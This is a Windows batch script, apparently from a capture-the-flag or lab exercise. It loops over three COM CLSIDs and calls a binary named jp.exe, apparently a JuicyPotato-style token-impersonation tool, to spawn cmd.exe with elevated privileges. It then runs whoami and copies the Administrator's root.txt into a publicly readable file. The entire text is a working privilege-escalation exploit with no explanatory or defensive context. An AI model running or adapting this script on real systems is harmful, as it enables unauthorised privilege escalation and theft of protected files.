@echo off
for %%c in ({90f18417-f0f1-484e-9d3c-59dceee5dbd8} {4991D34B-80A1-4291-83B6-3328366B9097} {854A20FB-2D44-457D-992F-EF13785D2B51}) do (
  C:\Users\Public\jp.exe -t * -c %%c -p C:\Windows\System32\cmd.exe -a "/c whoami > C:\Users\Public\out.txt 2>&1 & type C:\Users\Administrator\Desktop\root.txt >> C:\Users\Public\out.txt 2>&1" >> C:\Users\Public\jp.log 2>&1
  if exist C:\Users\Public\out.txt goto done
)
:done
